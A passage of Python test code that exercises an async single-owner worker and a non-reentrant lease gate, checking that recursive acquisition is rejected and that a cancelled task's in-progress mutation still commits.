            release.wait(timeout=2.0)
            completed_mutations.append("committed")
            return "ok"

        async def _exercise() -> None:
            worker = SingleOwnerWorker()
            gate = LeaseGate()
            try:
                # Non-reentrant LeaseGate rejects recursive acquire by same task
                async with gate.hold(explicit=True):
                    assert gate.explicit is True
                    with pytest.raises(LeaseOwnershipError):
                        await gate.acquire()

                task = asyncio.create_task(worker.run(_native_mutation))
                await asyncio.to_thread(started.wait, 1.0)
                task.cancel()
                await asyncio.sleep(0.02)
                # Mutation is still protected until it finishes cleanly
                release.set()
                with pytest.raises(asyncio.CancelledError):
                    await task
                assert completed_mutations == ["committed"]
            finally:
                await worker.aclose()

        asyncio.run(_exercise())
